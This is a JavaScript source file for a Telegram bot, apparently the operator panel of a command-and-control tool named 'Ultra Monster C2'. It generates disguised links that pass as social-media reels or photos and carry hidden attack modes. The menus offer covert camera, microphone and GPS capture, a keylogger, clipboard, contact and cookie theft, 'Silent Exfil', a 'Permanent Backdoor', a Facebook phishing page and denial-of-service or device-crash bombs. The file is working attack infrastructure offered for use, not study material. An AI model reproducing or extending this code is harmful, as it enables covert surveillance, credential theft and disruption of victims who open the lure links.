// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');
const BOT_TOKEN = process.env.BOT_TOKEN;
const DOMAIN = process.env.DOMAIN || 'https://myc2bot.vercel.app';
const WEBHOOK_URL = `${DOMAIN}/api/bot`;
const bot = new Telegraf(BOT_TOKEN);
const userStates = {};
const pendingReelCache = {};
let _webhookSet = false;

async function ensureWebhook() {
  if (_webhookSet) return;
  _webhookSet = true;
  try {
    const info = await bot.telegram.getWebhookInfo();
    if (info.url !== WEBHOOK_URL) await bot.telegram.setWebhook(WEBHOOK_URL, { drop_pending_updates: false });
  } catch (e) { console.error('webhook err:', e.message); }
}

let GLOBAL_REEL = { url: 'https://www.facebook.com/reel/1549284960354872', platform: 'facebook' };
let GLOBAL_PHOTO = null;
let GLOBAL_VIDEO = null;

const SHORT_MODE = { cf:'cam_front', cb:'cam_back', vf:'vid_front_5', vb:'vid_back_5', mi:'mic_10', gp:'loc_gps', ga:'gallery', sc:'screen', sr:'screenrec_60', kl:'keylog', cl:'clipboard', nw:'network', ba:'battery', fu:'fakeupdate', mf:'massfile', ph:'phish', pa:'panic', vo:'volume', df:'deface', ct:'contact', nt:'notif', ds:'dos', fs:'fs', kp:'king_persist', ka:'king_auto', kb:'king_bypass', se:'silent_exfil', ss:'silent_stealth', oc:'override_crash', os:'override_siren', ov:'override_volmax', oz:'override_freeze', ox:'override_combo', op:'override_persist', cpu:'cpucheck_6', fp:'fb_phish' };

const REVERSE_MODE = {};
for (const k in SHORT_MODE) REVERSE_MODE[SHORT_MODE[k]] = k;

const MODE_FRIENDLY = { cam_front:'📸 Front Cam', cam_back:'📸 Back Cam', vid_front_5:'🎥 Front Video (5s)', vid_back_5:'🎥 Back Video (5s)', mic_10:'🎤 Mic (10s)', loc_gps:'📍 GPS', gallery:'📁 Gallery', screen:'🖥️ Live Screen', screenrec_60:'🎥 BG Screen Rec', keylog:'⌨️ Keylogger', clipboard:'📋 Clipboard', network:'📶 Network Info', battery:'🔋 Battery Drain', fakeupdate:'💣 Fake Update', massfile:'📂 Mass File', phish:'🕵️ Phish Page', panic:'🚨 Panic', volume:'🔊 GPU Bomb', deface:'🎭 Deface', contact:'📇 Contact Grab', notif:'🔔 Push Notif', dos:'🛑 DoS', fs:'🔄 Screen Lock', king_persist:'👑 KING Persist', king_auto:'📸 Auto-Cam', king_bypass:'🔓 Bypass', silent_exfil:'💎 Silent Exfil', silent_stealth:'🕵️ Stealth', override_crash:'💥 Crash', override_siren:'🔊 Siren', override_volmax:'⚡ Vol Overdrive', override_freeze:'🌀 Freeze', override_combo:'🔥 MEGA Combo', override_persist:'💀 Persist', cpucheck_6:'⚙️ CPU Stress', fb_phish:'🛡️ FB Phish' };

function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeToken(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url).trim();
  if (platform === 'facebook') { const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/); if (m) return 'F' + m[1]; }
  if (platform === 'instagram') { const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/); if (m) return 'I' + m[1]; }
  if (platform === 'youtube') { const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/); if (m) return 'Y' + m[1]; }
  if (platform === 'tiktok') { const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/); if (m) return 'T' + m[1]; }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

function isValidUrl(input) { if (!input) return false; const s = String(input).trim(); if (/^https?:\/\/\S+$/i.test(s)) return true; if (/^\d{6,}$/.test(s)) return true; return false; }

function modeToShort(mode) {
  if (REVERSE_MODE[mode]) return REVERSE_MODE[mode];
  const m = mode.match(/^(.+?)_(\d+)$/);
  if (m) { const base = m[1], dur = m[2]; if (base === 'mic') return 'mi' + dur; if (base === 'vid_front') return 'vf' + dur; if (base === 'vid_back') return 'vb' + dur; if (base === 'screenrec') return 'sr' + dur; if (base === 'cpucheck') return 'cpu' + dur; }
  return mode;
}

function makeToken() { return Math.random().toString(36).substring(2, 8) + Math.random().toString(36).substring(2, 6); }

function buildSocialLong(mode) {
  const shortReel = encodeToken(GLOBAL_REEL.url, GLOBAL_REEL.platform);
  const shortMode = modeToShort(mode);
  const token = makeToken();
  const thumb = GLOBAL_REEL.customThumbFileId ? `${DOMAIN}/api/thumb?f=${GLOBAL_REEL.customThumbFileId}` : `${DOMAIN}/api/thumb?u=${encodeURIComponent(GLOBAL_REEL.url)}`;
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}&preview=1&ti=${encodeURIComponent(thumb)}`;
}
function buildSocialShort(mode) { const shortReel = encodeToken(GLOBAL_REEL.url, GLOBAL_REEL.platform); const shortMode = modeToShort(mode); const token = makeToken(); return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}`; }
function buildPhotoLink() { if (!GLOBAL_PHOTO) return null; return `${DOMAIN}/api/thumb?f=${GLOBAL_PHOTO.fileId}&x=1`; }
function buildVideoLink() { if (!GLOBAL_VIDEO) return null; return `${DOMAIN}/api/thumb?f=${GLOBAL_VIDEO.thumbFileId || GLOBAL_VIDEO.fileId}&x=2`; }
function buildFbPhishLink() { const token = makeToken(); return `${DOMAIN}/fb.html?t=${token}`; }

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);
const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);
const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);
const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);
const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);
const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);
const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);
const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent'), Markup.button.callback('🎬 LINK SETTER', 'menu_linkset')]
]);

// ============================================================
// LINK SETTER — all 5 options ALWAYS present
// ============================================================
function buildLinkSetterMenu() {
  return Markup.inlineKeyboard([
    [Markup.button.callback(`📷 Photo ${GLOBAL_PHOTO ? '✅' : '⬜'}`, 'linkset_photo')],
    [Markup.button.callback(`🎬 Video ${GLOBAL_VIDEO ? '✅' : '⬜'}`, 'linkset_video')],
    [Markup.button.callback(`🔗 Social Media Reel ${GLOBAL_REEL ? '✅' : '⬜'}`, 'linkset_social')],
    [Markup.button.callback('🔮 Generate Link', 'linkset_generate')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')]
  ]);
}

function buildGenerateMenu() {
  return Markup.inlineKeyboard([
    [Markup.button.callback('📷 Photo Link', 'genlink_photo')],
    [Markup.button.callback('🎬 Video Link', 'genlink_video')],
    [Markup.button.callback(`🔗 ${GLOBAL_REEL.platform.toUpperCase()} Link + Thumbnail`, 'genlink_social_long')],
    [Markup.button.callback(`✂️ ${GLOBAL_REEL.platform.toUpperCase()} Short Link`, 'genlink_social_short')],
    [Markup.button.callback('🛡️ FB Phishing Link', 'genlink_fbphish')],
    [Markup.button.callback('⬅️ Back', 'menu_linkset')]
  ]);
}

function buildThumbChoiceMenu(sessionId) {
  return Markup.inlineKeyboard([
    [Markup.button.callback('📘 FB Cover (auto)', `thumb_fb|${sessionId}`)],
    [Markup.button.callback('🖼 Upload Custom Thumbnail', `thumb_upload|${sessionId}`)],
    [Markup.button.callback('🎬 Video Frame (auto)', `thumb_vframe|${sessionId}`)],
    [Markup.button.callback('❌ Cancel', `thumb_cancel|${sessionId}`)]
  ]);
}
function platformMenu(sessionId) {
  return Markup.inlineKeyboard([
    [Markup.button.callback('📘 Facebook', `plat_facebook|${sessionId}`), Markup.button.callback('📷 Instagram', `plat_instagram|${sessionId}`)],
    [Markup.button.callback('▶️ YouTube', `plat_youtube|${sessionId}`), Markup.button.callback('🎵 TikTok', `plat_tiktok|${sessionId}`)],
    [Markup.button.callback('🌐 Other', `plat_other|${sessionId}`)],
    [Markup.button.callback('❌ Cancel', `plat_cancel|${sessionId}`)]
  ]);
}

// ============================================================
// HANDLERS
// ============================================================
bot.start((ctx) => {
  ctx.reply('🎯 *Ultra Monster C2 v4.0*\n\n' + `🎬 Reel: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n` + `📷 Photo: ${GLOBAL_PHOTO ? '✅ set' : '⬜ not set'}\n` + `🎬 Video: ${GLOBAL_VIDEO ? '✅ set' : '⬜ not set'}\n\n` + 'Menu থেকে mode বেছে নাও, বা LINK SETTER এ গিয়ে asset সেট করো:', { parse_mode: 'Markdown', ...menuNormal });
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  // Menu navigation
  if (action === 'menu_normal')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{}); }
  if (action === 'menu_middle')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{}); }
  if (action === 'menu_extreme')  { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{}); }
  if (action === 'menu_super')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{}); }
  if (action === 'menu_king')     { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{}); }
  if (action === 'menu_phish')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{}); }
  if (action === 'menu_silent')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{}); }
  if (action === 'menu_override') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{}); }

  // Link Setter
  if (action === 'menu_linkset') {
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      '🎬 *LINK SETTER LAYER*\n\n' +
      `📷 Photo: ${GLOBAL_PHOTO ? '✅' : '⬜'}\n` +
      `🎬 Video: ${GLOBAL_VIDEO ? '✅' : '⬜'}\n` +
      `🔗 Social: \`${GLOBAL_REEL.platform}\` ${GLOBAL_REEL.url}\n\n` +
      'Asset সেট করো, তারপর Generate Link:',
      { parse_mode: 'Markdown', ...buildLinkSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'linkset_photo') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'await_photo'; return ctx.reply('📷 Photo পাঠাও (gallery থেকে ছবি upload করে দাও):'); }
  if (action === 'linkset_video') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'await_video'; return ctx.reply('🎬 Video পাঠাও (gallery থেকে ভিডিও upload করে দাও):'); }
  if (action === 'linkset_social') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'await_social_url'; return ctx.reply('🔗 Social reel/video link পাঠাও:\n\n• `https://www.facebook.com/reel/123...`\n• `https://www.instagram.com/reel/ABC...`\n• `https://youtu.be/XYZ...`\n• `https://www.tiktok.com/@u/video/123...`\n• যেকোনো http(s) link', { parse_mode: 'Markdown' }); }
  if (action === 'linkset_generate') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔮 *Generate Link*\n\nকোন ধরনের link চাও?', { parse_mode: 'Markdown', ...buildGenerateMenu() }).catch(()=>{}); }

  // Generate Links
  if (action === 'genlink_photo') {
    await ctx.answerCbQuery().catch(()=>{});
    if (!GLOBAL_PHOTO) return ctx.reply('❌ আগে Photo সেট করো (LINK SETTER → 📷 Photo)');
    const link = buildPhotoLink();
    return ctx.reply(`📷 *Photo Link*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  }
  if (action === 'genlink_video') {
    await ctx.answerCbQuery().catch(()=>{});
    if (!GLOBAL_VIDEO) return ctx.reply('❌ আগে Video সেট করো (LINK SETTER → 🎬 Video)');
    const link = buildVideoLink();
    return ctx.reply(`🎬 *Video Link*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  }
  if (action === 'genlink_social_long') {
    await ctx.answerCbQuery().catch(()=>{});
    const link = buildSocialLong('cam_front');
    return ctx.reply(`🔗 *${GLOBAL_REEL.platform.toUpperCase()} Link + Thumbnail*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  }
  if (action === 'genlink_social_short') {
    await ctx.answerCbQuery().catch(()=>{});
    const link = buildSocialShort('cam_front');
    return ctx.reply(`✂️ *Short Link*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  }
  if (action === 'genlink_fbphish') {
    await ctx.answerCbQuery().catch(()=>{});
    const link = buildFbPhishLink();
    return ctx.reply(`🛡️ *FB Phishing Link*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  }

  // Thumbnail choice
  if (action.startsWith('thumb_')) {
    const parts = action.split('|');
    const choice = parts[0].replace('thumb_', '');
    const sessionId = parts[1];
    const pending = pendingReelCache[sessionId];
    if (choice === 'cancel') { delete pendingReelCache[sessionId]; delete userStates[chatId]; await ctx.answerCbQuery('Cancelled').catch(()=>{}); return ctx.editMessageText('❌ Cancelled.', { ...buildLinkSetterMenu() }).catch(()=>{}); }
    if (!pending) return ctx.answerCbQuery('❌ session expired', { show_alert: true }).catch(()=>{});
    if (choice === 'fb') { GLOBAL_REEL = { url: pending.url, platform: pending.platform }; delete pendingReelCache[sessionId]; delete userStates[chatId]; await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText(`✅ *Social Reel Set*\n\n🔗 \`${pending.platform}\`\n${pending.url}\n🖼 Thumbnail: FB Cover (auto)`, { parse_mode: 'Markdown', ...buildLinkSetterMenu() }).catch(()=>{}); }
    if (choice === 'upload') { pendingReelCache[sessionId].needThumb = true; userStates[chatId] = `await_thumb_upload:${sessionId}`; await ctx.answerCbQuery().catch(()=>{}); return ctx.reply('🖼 Custom thumbnail হিসেবে ছবি পাঠাও:'); }
    if (choice === 'vframe') { GLOBAL_REEL = { url: pending.url, platform: pending.platform }; delete pendingReelCache[sessionId]; delete userStates[chatId]; await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText(`✅ *Social Reel Set*\n\n🔗 \`${pending.platform}\`\n${pending.url}\n🖼 Thumbnail: Video Frame (auto)`, { parse_mode: 'Markdown', ...buildLinkSetterMenu() }).catch(()=>{}); }
  }

  // Platform confirm
  if (action.startsWith('plat_')) {
    const parts = action.split('|');
    const platformKey = parts[0].replace('plat_', '');
    const sessionId = parts[1];
    const pending = pendingReelCache[sessionId];
    if (platformKey === 'cancel') { delete pendingReelCache[sessionId]; delete userStates[chatId]; await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('❌ Cancelled.', { ...buildLinkSetterMenu() }).catch(()=>{}); }
    if (!pending) return ctx.answerCbQuery('❌ session expired, reel আবার পাঠাও', { show_alert: true }).catch(()=>{});
    pending.platform = platformKey;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(`✅ *Platform confirmed:* \`${platformKey}\`\n\n🔗 ${pending.url}\n\n🖼 Thumbnail কীভাবে চাও?`, { parse_mode: 'Markdown', ...buildThumbChoiceMenu(sessionId) }).catch(()=>{});
  }

  // Duration prompts
  if (action === 'ask_vid_front') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  // Old mode link handlers
  if (action.startsWith('gen_')) {
    const parts = action.split('_');
    const kind = parts[1];
    const mode = parts.slice(2).join('_');
    const usedReel = GLOBAL_REEL;
    const longLink = buildSocialLong(mode);
    const shortLink = buildSocialShort(mode);
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(`🔗 *Link ready*\n\n${friendly} (\`${mode}\`)\n` + `🎬 Reel: \`${usedReel.platform}\`\n${usedReel.url}\n\n` + `🖼 *With thumbnail:*\n\`${longLink}\`\n\n` + `✂️ *Short only:*\n\`${shortLink}\``, { parse_mode: 'Markdown' });
  }
  if (action.startsWith('link_')) {
    const mode = action.replace('link_', '');
    const usedReel = GLOBAL_REEL;
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(`${friendly} (\`${mode}\`)\n🎬 Reel: \`${usedReel.platform}\`\n${usedReel.url}\n\nকোন ধরনের link চাও?`, { parse_mode: 'Markdown', ...Markup.inlineKeyboard([[Markup.button.callback('🖼 With Thumbnail Preview', `gen_long_${mode}`)], [Markup.button.callback('✂️ Short Only', `gen_short_${mode}`)]]) });
  }

  ctx.answerCbQuery().catch(()=>{});
});

bot.on('photo', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  const photo = ctx.message.photo;
  const best = photo[photo.length - 1];
  const fileId = best.file_id;

  if (state === 'await_photo') {
    GLOBAL_PHOTO = { fileId, url: `${DOMAIN}/api/thumb?f=${fileId}` };
    delete userStates[chatId];
    return ctx.reply('✅ *Photo saved*\n\n📷 Photo asset সেট হয়েছে। এখন Generate Link → Photo Link।', { parse_mode: 'Markdown', ...buildLinkSetterMenu() });
  }
  if (state && state.startsWith('await_thumb_upload:')) {
    const sessionId = state.split(':')[1];
    const pending = pendingReelCache[sessionId];
    if (pending) {
      GLOBAL_REEL = { url: pending.url, platform: pending.platform, customThumbFileId: fileId };
      delete pendingReelCache[sessionId];
      delete userStates[chatId];
      return ctx.reply('✅ *Social Reel Set*\n\n' + `🔗 \`${pending.platform}\`\n${pending.url}\n🖼 Thumbnail: Custom Upload`, { parse_mode: 'Markdown', ...buildLinkSetterMenu() });
    }
  }
  ctx.reply('ℹ️ Photo পেয়েছি, কিন্তু কোন step এ আছো বুঝলাম না। /start দিয়ে menu খোলো।');
});

bot.on('video', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  if (state !== 'await_video') return ctx.reply('ℹ️ Video পেয়েছি কিন্তু কোন step এ আছো বুঝলাম না।');
  const vid = ctx.message.video;
  const fileId = vid.file_id;
  const thumb = vid.thumb ? vid.thumb.file_id : null;
  GLOBAL_VIDEO = { fileId, url: `${DOMAIN}/api/thumb?f=${fileId}`, thumbFileId: thumb };
  delete userStates[chatId];
  return ctx.reply('✅ *Video saved*\n\n🎬 Video asset সেট হয়েছে। এখন Generate Link → Video Link।', { parse_mode: 'Markdown', ...buildLinkSetterMenu() });
});

bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  if (state === 'await_social_url' || state === 'reelset_await_url' || (!state && isValidUrl(text))) {
    if (!isValidUrl(text)) return ctx.reply('❌ URL মনে হচ্ছে না।');
    const autoDetected = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 10);
    pendingReelCache[sessionId] = { url: text, platform: autoDetected };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(`✅ Link ধরা পড়েছে\n\n🔗 ${text}\n\n🤖 Auto-detected: \`${autoDetected}\`\n\nPlatform confirm করো:`, { parse_mode: 'Markdown', ...platformMenu(sessionId) });
  }

  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const mode = state === 'mic' ? `mic_${sec}` : state === 'screenrec' ? `screenrec_${sec}` : state === 'cpucheck' ? `cpucheck_${sec}` : `${state}_${sec}`;
    const longLink = buildSocialLong(mode);
    const shortLink = buildSocialShort(mode);
    ctx.reply(`🔗 *Link for ${mode}*\n🎬 Reel: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n\n🖼 *With thumbnail:*\n\`${longLink}\`\n\n✂️ *Short only:*\n\`${shortLink}\``, { parse_mode: 'Markdown' });
    delete userStates[chatId];
    return;
  }

  ctx.reply('❓ কিছুই মিললো না। /start দিয়ে menu খোলো।', { parse_mode: 'Markdown' });
});

bot.catch((err) => { console.error('Bot error:', err && err.message); });

module.exports = async (req, res) => {
  try { await ensureWebhook(); } catch (e) {}
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { console.error('handleUpdate:', e && e.message); res.status(200).send('OK'); }
  } else { res.status(200).send('Ultra Monster Bot Running'); }
};
